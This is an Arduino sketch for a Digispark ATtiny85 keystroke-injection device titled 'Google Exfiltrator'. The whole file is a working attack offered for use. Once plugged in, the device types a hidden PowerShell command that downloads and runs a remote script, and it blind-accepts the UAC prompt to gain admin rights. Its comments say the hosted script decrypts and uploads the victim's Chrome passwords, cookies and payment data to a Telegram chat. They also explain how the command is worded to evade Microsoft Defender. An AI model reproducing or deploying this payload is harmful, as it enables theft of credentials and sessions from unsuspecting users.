#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/*
 * Google Exfiltrator - Digispark ATtiny85 payload.
 *
 * Zips the signed-in user's Chrome data (saved passwords, cookies, history,
 * bookmarks, form/payment data) and sends the archives to a Telegram chat.
 * Passwords and cookies are decrypted on the target before they leave it.
 *
 * Flash with the Arduino IDE + Digistump AVR boards package (16.5 MHz).
 */

/*
 * The script lives on the webhook service, not in this sketch. The crypto is
 * about 4 KB of PowerShell: typed by hand at one HID report per 10 ms poll it
 * is minutes of keystrokes, and one dropped character kills the run. Here the
 * device types a six-word PowerShell one-liner, downloads the script, runs it,
 * and the script re-launches itself elevated.
 *
 * If you iterate on the script, nothing here needs reflashing.
 *
 * PATH/TOKEN is the webhook route and only the bot token is taken from it:
 *   GET  PATH/TOKEN            -> GoogleExfil.ps1
 *   GET  PATH/TOKEN/<name>.cs  -> helper sources
 *   POST PATH/TOKEN            -> archive upload
 * The chat is a form/JSON field, so no second secret has to be typed.
 */
#define URL "https://YOUR-APP.onrender.com/PATH/TOKEN"

/* The chat the archives are sent to. */
#define CHAT "YOUR-CHAT-ID"

#define LED_PIN 1

#define IDLE_ON_MS 120
#define IDLE_OFF_MS 880

/*
 * The UAC consent prompt.
 *
 * PowerShell starts, fetches the script, and calls Start-Process -Verb RunAs,
 * which raises the "Do you want to allow this app to make changes?" dialog.
 * That dialog takes keyboard focus and its default button is Yes, with the
 * access key Alt+Y -- so the device can answer it itself, as the Hak5
 * reference payload does.
 *
 * The dialog arrives when the *fetch* finishes, not when Enter is pressed, and
 * a cold host can take 20-30 s to answer. The typed line hands the downloaded
 * text to the script as $g, so the script writes itself to disk instead of
 * fetching again -- measured, a 20 s server delay put the dialog at 41.6 s
 * before that change and 22.4 s after. So the presses span a window rather
 * than clustering near Enter: UAC_TRIES presses, UAC_GAP_MS apart, from
 * UAC_WAIT_MS.
 *
 * A press with no dialog up is harmless: the console is hidden (-w h), so the
 * keys land on nothing. That is what makes a wide window safe. Values below
 * give a window from 3 s to 41 s, covering a warm host (~2 s measured) and a
 * cold one (~22 s measured).
 *
 * The cost is that a warm run keeps pressing after the dialog is answered, so
 * the light stays on until the window ends. That is the price of being unable
 * to observe anything; getting the elevation right wins.
 */
#define UAC_WAIT_MS 3000
#define UAC_TRIES 20
#define UAC_GAP_MS 1900

/*
 * How long the light stays solid ON after the last UAC press, at the end of
 * which it pulses three times and goes out.
 *
 * This is a budget, not observation: USB carries nothing back, so the MCU
 * cannot see the upload finish. It is kept close to the measured run, because
 * every second here is a second the light stays on after the work is done and
 * the board looks stuck. 20 s covers the measured 15 s with margin; the light
 * is then out about 61 s after Enter on a warm host, and the Caps Lock pulses
 * are the script's own progress signal if it is still running.
 */
#define BUSY_MS 20000

/*
 * WHY THE SCRIPT IS NOT INLINE
 *   It would be ~4 KB of PROGMEM holding C, C# AND PowerShell, with the C
 *   compiled by Add-Type on the target. Hosting it means the target fetches one
 *   text file, the sketch stays small, and fixes ship without a reflash.
 *
 * WHY THE UAC PROMPT IS ACCEPTED
 *   Everything encrypted in Chrome is app-bound (v20 since Chrome 127-ish): the
 *   key sits behind SYSTEM DPAPI in the System CNG store and is only reachable
 *   from lsass's token. That needs admin. The user here is a local
 *   administrator, so elevation is a single click on the licence that Windows
 *   already retains, not a password. On a non-admin target the run still
 *   delivers the raw databases, undecrypted, and says so in the report.
 *
 * WHY CHROME IS CLOSED FIRST
 *   While Chrome runs, Default\Network\Cookies is held in a way no reader can
 *   open: File.Copy, File.Open with every sharing flag, and esentutl all fail
 *   with "being used by another process". Only Login Data, Web Data, History and
 *   Bookmarks copy while it is running. The script stops Chrome, copies, and
 *   relaunches it. Tabs come back on restore.
 *
 * WHY THE VALUES ARE TRUNCATED
 *   A cookie is identified by host and name; the value is the bulk. Values are
 *   cut at 512 characters, which keeps a 3 MB cookie database readable in a
 *   chat window instead of a screen of base64.
 *
 * WHY THE REPORT IS A FILE
 *   It is built as UTF-8 on purpose: the target's code page mangles non-ASCII
 *   site and folder names otherwise.
 *
 * NOTE: the light tracks a time budget, not the run. Nothing is sent back over
 *   HID, so the MCU cannot see the upload finish. The light says the expected
 *   time is up, not that the archive arrived.
 */

/*
 * The exact words matter to Defender, not just the meaning: this shape is
 * `iwr -useb` + `.Content` + `iex`, not `irm` piped into `iex`. The old
 * `iex((irm "$Api/x.ps1"))` is flagged Trojan:Win32/ClickFix.DBZ!MTB and the
 * process is killed outright with "Access is denied." before running. See the
 * README; retest on the real machine after any change here.
 */
const char SCRIPT[] PROGMEM =
  "powershell -nop -w h -c \"$u='" URL "';$c='" CHAT "';$g=(iwr -useb \"$u/GoogleExfil.ps1\").Content;iex($g)\"";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

/* Three slow pulses, then the light goes out. */
void blinkDone() {
  for (uint8_t i = 0; i < 3; i++) {
    digitalWrite(LED_PIN, HIGH);
    DigiKeyboard.delay(IDLE_ON_MS);
    digitalWrite(LED_PIN, LOW);
    DigiKeyboard.delay(IDLE_OFF_MS);
  }
  DigiKeyboard.delay(1200);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  /* Two quick blinks on plug-in: alive, about to type. */
  for (uint8_t i = 0; i < 2; i++) {
    digitalWrite(LED_PIN, HIGH);
    DigiKeyboard.delay(80);
    digitalWrite(LED_PIN, LOW);
    DigiKeyboard.delay(120);
  }

  /* Let the desktop see the keyboard */
  DigiKeyboard.delay(3000);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  /* ---- Open a console ---- */
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(700);
  DigiKeyboard.print("cmd");
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);

  /* ---- Hand over to the hosted script ---- */
  typeProgmem(SCRIPT);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);

  /*
   * ---- Answer the UAC prompt ----
   * Alt+Y is the dialog's "Yes" access key. Sent blind: nothing comes back over
   * USB, so this is a timed pair of guesses, not a confirmation. The console is
   * hidden, so presses that miss are lost rather than typed into anything.
   */
  DigiKeyboard.delay(UAC_WAIT_MS);
  for (uint8_t i = 0; i < UAC_TRIES; i++) {
    DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);
    DigiKeyboard.delay(UAC_GAP_MS);
  }

  /* ---- Busy ---- */
  DigiKeyboard.delay(BUSY_MS);

  /*
   * ---- Finished: signal once, then go dark ----
   * Three slow pulses say the run is over; after them the light goes out and
   * stays out, so an unplugged-but-powered board is dark rather than blinking
   * for as long as it is held. Nothing restarts the pulse: a light on the desk
   * is only interesting until it has been read.
   */
  blinkDone();
  digitalWrite(LED_PIN, LOW);
}

/* Nothing to do after setup(). */
void loop() {
}
